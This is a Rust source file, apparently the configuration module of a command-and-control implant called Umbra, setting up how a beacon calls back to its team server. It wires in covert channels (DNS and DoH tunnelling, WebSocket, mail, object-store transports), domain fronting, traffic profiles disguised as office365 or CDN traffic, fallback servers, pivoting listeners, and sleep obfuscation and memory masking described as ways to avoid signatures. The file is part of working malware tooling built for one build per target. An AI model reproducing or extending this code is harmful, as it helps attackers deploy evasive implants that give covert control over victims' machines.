//! Beacon configuration.
//!
//! Defaults are baked in at compile time from environment variables, which is
//! how implants are normally generated (one build per target):
//!
//!   UMBRA_SERVER=10.0.0.5:4001 UMBRA_PSK=<64 hex chars> cargo build --release
//!
//! The same variables can be overridden at runtime, which is handy for lab
//! testing without rebuilding.

use std::env;

pub const COMPILED_SERVER: &str = match option_env!("UMBRA_SERVER") {
    Some(v) => v,
    None => "127.0.0.1:4001",
};
pub const COMPILED_TRANSPORT: &str = match option_env!("UMBRA_TRANSPORT") {
    Some(v) => v,
    None => "tcp",
};
pub const COMPILED_HTTP_PATH: &str = match option_env!("UMBRA_HTTP_PATH") {
    Some(v) => v,
    None => "/api/v1/beacon",
};
pub const COMPILED_HTTP_PROFILE: &str = match option_env!("UMBRA_HTTP_PROFILE") {
    Some(v) => v,
    None => "",
};
pub const COMPILED_PSK: &str = match option_env!("UMBRA_PSK") {
    Some(v) => v,
    None => "",
};
pub const COMPILED_AGENT_ID: &str = match option_env!("UMBRA_AGENT_ID") {
    Some(v) => v,
    None => "",
};
pub const COMPILED_SLEEP: &str = match option_env!("UMBRA_SLEEP") {
    Some(v) => v,
    None => "5",
};
pub const COMPILED_JITTER: &str = match option_env!("UMBRA_JITTER") {
    Some(v) => v,
    None => "20",
};
pub const COMPILED_DNS_RESOLVER: &str = match option_env!("UMBRA_DNS_RESOLVER") {
    Some(v) => v,
    None => "127.0.0.1:5353",
};
pub const COMPILED_DNS_DOMAIN: &str = match option_env!("UMBRA_DNS_DOMAIN") {
    Some(v) => v,
    None => "umbra.local",
};
pub const COMPILED_DOH_URL: &str = match option_env!("UMBRA_DOH_URL") {
    Some(v) => v,
    None => "",
};
pub const COMPILED_WS_PATH: &str = match option_env!("UMBRA_WS_PATH") {
    Some(v) => v,
    None => "/api/v1/beacon",
};
pub const COMPILED_WS_HOST_HEADER: &str = match option_env!("UMBRA_WS_HOST_HEADER") {
    Some(v) => v,
    None => "",
};
pub const COMPILED_SERVERS: &str = match option_env!("UMBRA_SERVERS") {
    Some(v) => v,
    None => "",
};
pub const COMPILED_PROXY: &str = match option_env!("UMBRA_PROXY") {
    Some(v) => v,
    None => "",
};
pub const COMPILED_VPN_ADDR: &str = match option_env!("UMBRA_VPN_ADDR") {
    Some(v) => v,
    None => "",
};

pub const COMPILED_PEER_LISTEN: &str = match option_env!("UMBRA_PEER_LISTEN") {
    Some(v) => v,
    None => "",
};
pub const COMPILED_HTTP_PAD: &str = match option_env!("UMBRA_HTTP_PAD") {
    Some(v) => v,
    None => "0",
};
pub const COMPILED_HTTP_HOST_HEADER: &str = match option_env!("UMBRA_HTTP_HOST_HEADER") {
    Some(v) => v,
    None => "",
};

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Transport {
    Tcp,
    Http,
    /// The HTTP profile shapes inside TLS.
    Https,
    /// The DNS tunnel: the frames travel inside TXT records.
    Dns,
    /// The WebSocket transport: the frames travel in binary WebSocket frames.
    Ws,
    /// The mail transport: the frames are mailed out and the answer is
    /// picked up from the mailbox.
    Smtp,
    /// The object transport: the frames travel through an object store.
    S3,
    /// DNS over HTTPS: the tunnel queries of `dns` carried as RFC 8484
    /// `application/dns-message` posts, inside TLS where the platform
    /// has it (everywhere but android).
    Doh,
}

impl Transport {
    /// The transport of a name, as the server writes it.
    ///
    /// An unknown name has no transport: the route of the server may name
    /// a transport this beacon does not speak, and then the beacon keeps
    /// the one it has.
    pub fn parse(name: &str) -> Option<Transport> {
        match name.trim().to_ascii_lowercase().as_str() {
            "tcp" => Some(Transport::Tcp),
            "http" => Some(Transport::Http),
            "https" => Some(Transport::Https),
            "dns" => Some(Transport::Dns),
            "ws" | "websocket" => Some(Transport::Ws),
            "smtp" | "mail" => Some(Transport::Smtp),
            "s3" | "object" => Some(Transport::S3),
            "doh" => Some(Transport::Doh),
            _ => None,
        }
    }

    /// The name of the transport, as the server writes it.
    pub fn name(&self) -> &'static str {
        match self {
            Transport::Tcp => "tcp",
            Transport::Http => "http",
            Transport::Https => "https",
            Transport::Dns => "dns",
            Transport::Ws => "ws",
            Transport::Smtp => "smtp",
            Transport::S3 => "s3",
            Transport::Doh => "doh",
        }
    }
}

#[derive(Debug, Clone)]
pub struct Config {
    pub server: String,
    pub transport: Transport,
    pub http_path: String,
    pub agent_id: String,
    pub psk: Vec<u8>,
    pub sleep: u64,
    pub jitter: u32,
    pub verbose: bool,
    /// The resolver that answers for the tunnel domain.
    pub dns_resolver: String,
    /// The domain the tunnel answers for.
    pub dns_domain: String,
    /// The DoH resolver endpoint (the `doh` transport).
    pub doh_url: String,
    /// The route of the WebSocket upgrade request.
    pub ws_path: String,
    /// The Host header of the WebSocket upgrade request (domain fronting).
    /// An empty value means "host:port".
    pub ws_host_header: String,
    /// The Host header of the HTTP requests (domain fronting). An empty
    /// value means "host:port".
    pub http_host_header: String,
    /// The HTTP traffic profile: a built-in name (`stock`, `office365`, `cdn`,
    /// `health`) or profile text.  Empty means the stock channel, which is
    /// what every beacon before profiles existed spoke.
    pub http_profile: String,
    /// The bucket size the HTTP request bodies are padded to (0 = off).
    pub http_pad: u32,
    /// The SOCKS5 proxy the beacon dials through (empty = direct).
    pub proxy: String,
    /// The fallback addresses of the team server.
    ///
    /// When the first address is down, the beacon tries the next one, so a
    /// server that moves does not take the implant with it.
    pub servers: Vec<String>,
    /// Whether the beacon obfuscates its sleep interval (on by default).
    pub sleep_obfuscate: bool,
    /// Sleep masking: hide the memory footprint while the beacon sleeps.
    pub sleep_mask: Option<String>,
    /// The address of the peer listener (empty = no peer link).
    ///
    /// The beacon binds it, tells the server where it waits, and serves
    /// the pivots that are chained through this host.
    pub peer_listen: String,
    /// The endpoint of the layer-3 tunnel: "host:port".
    ///
    /// The tunnel is a transport of its own, so it has an address of its
    /// own: the beacon joins it with the key it already has.
    pub vpn_addr: String,
    /// The SMTP server of the mail transport: "host:port".
    pub smtp_addr: String,
    /// The POP3 server of the mail transport: "host:port".
    pub pop3_addr: String,
    /// The endpoint of the object store: "host:port".
    pub s3_endpoint: String,
    /// The region of the buckets of the object store.
    pub s3_region: String,
    /// The bucket the work of the agents waits in.
    pub s3_tasks_bucket: String,
    /// The bucket the answers of the agents go into.
    pub s3_results_bucket: String,
}

/// The address of a host and a port.
///
/// An IPv6 literal needs brackets: "::1" and 80 become "[::1]:80".  The
/// same shape is used in the Host header of the HTTP and the WebSocket
/// transport, so a server on an IPv6-only network works the same way.
pub fn host_port(host: &str, port: u16) -> String {
    let host = host.trim();
    if host.contains(':') && !host.starts_with('[') {
        return format!("[{host}]:{port}");
    }
    format!("{host}:{port}")
}

fn pick(name: &str, compiled: &str) -> String {
    match env::var(name) {
        Ok(v) if !v.trim().is_empty() => v.trim().to_string(),
        _ => compiled.to_string(),
    }
}

pub fn hex_decode(s: &str) -> Option<Vec<u8>> {
    let s = s.trim();
    if s.len() % 2 != 0 {
        return None;
    }
    let mut out = Vec::with_capacity(s.len() / 2);
    let bytes = s.as_bytes();
    let mut i = 0;
    while i < bytes.len() {
        let hi = (bytes[i] as char).to_digit(16)?;
        let lo = (bytes[i + 1] as char).to_digit(16)?;
        out.push(((hi << 4) | lo) as u8);
        i += 2;
    }
    Some(out)
}

pub fn hex_encode(b: &[u8]) -> String {
    let mut s = String::with_capacity(b.len() * 2);
    for byte in b {
        s.push_str(&format!("{byte:02x}"));
    }
    s
}

impl Config {
    /// Load configuration from env (falling back to the compiled defaults).
    pub fn load() -> Result<Config, String> {
        let transport_raw = pick("UMBRA_TRANSPORT", COMPILED_TRANSPORT).to_ascii_lowercase();
        let transport = match transport_raw.as_str() {
            "tcp" => Transport::Tcp,
            "http" => Transport::Http,
            "https" => Transport::Https,
            "dns" => Transport::Dns,
            "ws" | "websocket" => Transport::Ws,
            "smtp" | "mail" => Transport::Smtp,
            "s3" | "object" => Transport::S3,
            "doh" => Transport::Doh,
            other => {
                return Err(format!(
                    "unknown transport {other:?} (tcp|http|dns|ws|smtp|s3|doh)"
                ))
            }
        };

        let psk_raw = pick("UMBRA_PSK", COMPILED_PSK);
        // A missing PSK is not refused here: the command line is applied
        // after load(), and --psk must be able to supply what the
        // environment did not.  main() validates the merged result.
        let psk = if psk_raw.is_empty() {
            Vec::new()
        } else {
            let decoded =
                hex_decode(&psk_raw).ok_or_else(|| "UMBRA_PSK must be hex".to_string())?;
            if decoded.len() < 16 {
                return Err("UMBRA_PSK must decode to at least 16 bytes".to_string());
            }
            decoded
        };

        let mut agent_id = pick("UMBRA_AGENT_ID", COMPILED_AGENT_ID);
        if agent_id.is_empty() {
            agent_id = format!(
                "agent-{}",
                crate::config::hex_encode(&crate::crypto::random_bytes(4))
            );
        }

        let sleep = pick("UMBRA_SLEEP", COMPILED_SLEEP)
            .parse::<u64>()
            .map_err(|_| "UMBRA_SLEEP must be an integer".to_string())?;
        if sleep == 0 {
            return Err("UMBRA_SLEEP must be >= 1".to_string());
        }
        let jitter = pick("UMBRA_JITTER", COMPILED_JITTER)
            .parse::<u32>()
            .map_err(|_| "UMBRA_JITTER must be an integer".to_string())?;
        if jitter > 90 {
            return Err("UMBRA_JITTER must be <= 90".to_string());
        }

        // Sleep obfuscation is on unless it is explicitly switched off: a
        // beacon that checks in on a metronome is a beacon that is easy to
        // write a signature for.
        Ok(Config {
            server: pick("UMBRA_SERVER", COMPILED_SERVER),
            transport,
            http_path: pick("UMBRA_HTTP_PATH", COMPILED_HTTP_PATH),
            agent_id,
            psk,
            sleep,
            jitter,
            verbose: env::var("UMBRA_VERBOSE").map(|v| v == "1").unwrap_or(false),
            dns_resolver: pick("UMBRA_DNS_RESOLVER", COMPILED_DNS_RESOLVER),
            dns_domain: pick("UMBRA_DNS_DOMAIN", COMPILED_DNS_DOMAIN),
            doh_url: pick("UMBRA_DOH_URL", COMPILED_DOH_URL),
            ws_path: pick("UMBRA_WS_PATH", COMPILED_WS_PATH),
            ws_host_header: pick("UMBRA_WS_HOST_HEADER", COMPILED_WS_HOST_HEADER),
            http_host_header: pick("UMBRA_HTTP_HOST_HEADER", COMPILED_HTTP_HOST_HEADER),
            http_profile: pick("UMBRA_HTTP_PROFILE", COMPILED_HTTP_PROFILE),
            http_pad: pick("UMBRA_HTTP_PAD", COMPILED_HTTP_PAD)
                .parse::<u32>()
                .map_err(|_| "UMBRA_HTTP_PAD must be an integer".to_string())?,
            proxy: pick("UMBRA_PROXY", COMPILED_PROXY),
            servers: pick("UMBRA_SERVERS", COMPILED_SERVERS)
                .split(',')
                .map(|s| s.trim().to_string())
                .filter(|s| !s.is_empty())
                .collect(),
            sleep_obfuscate: env::var("UMBRA_SLEEP_OBFUSCATE")
                .map(|v| v != "0" && v.to_lowercase() != "false")
                .unwrap_or(true),
            sleep_mask: env::var("UMBRA_SLEEP_MASK").ok().filter(|v| !v.is_empty()),
            peer_listen: pick("UMBRA_PEER_LISTEN", COMPILED_PEER_LISTEN),
            vpn_addr: pick("UMBRA_VPN_ADDR", COMPILED_VPN_ADDR),
            smtp_addr: pick("UMBRA_SMTP_ADDR", ""),
            pop3_addr: pick("UMBRA_POP3_ADDR", ""),
            s3_endpoint: pick("UMBRA_S3_ENDPOINT", ""),
            s3_region: pick("UMBRA_S3_REGION", "us-east-1"),
            s3_tasks_bucket: pick("UMBRA_S3_TASKS_BUCKET", "umbra-tasks"),
            s3_results_bucket: pick("UMBRA_S3_RESULTS_BUCKET", "umbra-results"),
        })
    }

    /// The environment a process that takes over the work of the implant
    /// inherits.
    ///
    /// The list carries the identity of the agent and the address of the
    /// server, so the process that takes over reconnects as the same agent
    /// and the task stream survives the move.  The key travels with it:
    /// the new process cannot talk to the server without it.
    pub fn handover(&self) -> Vec<(String, String)> {
        let mut env: Vec<(String, String)> = vec![
            ("UMBRA_SERVER".to_string(), self.server.clone()),
            (
                "UMBRA_TRANSPORT".to_string(),
                self.transport.name().to_string(),
            ),
            ("UMBRA_PSK".to_string(), hex_encode(&self.psk)),
            ("UMBRA_AGENT_ID".to_string(), self.agent_id.clone()),
            ("UMBRA_SLEEP".to_string(), self.sleep.to_string()),
            ("UMBRA_JITTER".to_string(), self.jitter.to_string()),
        ];
        if !self.http_path.is_empty() {
            env.push(("UMBRA_HTTP_PATH".to_string(), self.http_path.clone()));
        }
        if !self.http_host_header.is_empty() {
            env.push((
                "UMBRA_HTTP_HOST_HEADER".to_string(),
                self.http_host_header.clone(),
            ));
        }
        if !self.http_profile.is_empty() {
            env.push(("UMBRA_HTTP_PROFILE".to_string(), self.http_profile.clone()));
        }
        if self.http_pad > 0 {
            env.push(("UMBRA_HTTP_PAD".to_string(), self.http_pad.to_string()));
        }
        if !self.ws_path.is_empty() {
            env.push(("UMBRA_WS_PATH".to_string(), self.ws_path.clone()));
        }
        if !self.ws_host_header.is_empty() {
            env.push((
                "UMBRA_WS_HOST_HEADER".to_string(),
                self.ws_host_header.clone(),
            ));
        }
        if !self.dns_resolver.is_empty() {
            env.push(("UMBRA_DNS_RESOLVER".to_string(), self.dns_resolver.clone()));
        }
        if !self.dns_domain.is_empty() {
            env.push(("UMBRA_DNS_DOMAIN".to_string(), self.dns_domain.clone()));
        }
        if !self.doh_url.is_empty() {
            env.push(("UMBRA_DOH_URL".to_string(), self.doh_url.clone()));
        }
        if !self.smtp_addr.is_empty() {
            env.push(("UMBRA_SMTP_ADDR".to_string(), self.smtp_addr.clone()));
        }
        if !self.pop3_addr.is_empty() {
            env.push(("UMBRA_POP3_ADDR".to_string(), self.pop3_addr.clone()));
        }
        if !self.s3_endpoint.is_empty() {
            env.push(("UMBRA_S3_ENDPOINT".to_string(), self.s3_endpoint.clone()));
        }
        if !self.s3_region.is_empty() {
            env.push(("UMBRA_S3_REGION".to_string(), self.s3_region.clone()));
        }
        if !self.s3_tasks_bucket.is_empty() {
            env.push((
                "UMBRA_S3_TASKS_BUCKET".to_string(),
                self.s3_tasks_bucket.clone(),
            ));
        }
        if !self.s3_results_bucket.is_empty() {
            env.push((
                "UMBRA_S3_RESULTS_BUCKET".to_string(),
                self.s3_results_bucket.clone(),
            ));
        }
        if !self.proxy.is_empty() {
            env.push(("UMBRA_PROXY".to_string(), self.proxy.clone()));
        }
        if !self.servers.is_empty() {
            env.push(("UMBRA_SERVERS".to_string(), self.servers.join(",")));
        }
        if !self.peer_listen.is_empty() {
            env.push(("UMBRA_PEER_LISTEN".to_string(), self.peer_listen.clone()));
        }
        if !self.vpn_addr.is_empty() {
            env.push(("UMBRA_VPN_ADDR".to_string(), self.vpn_addr.clone()));
        }
        env
    }
}
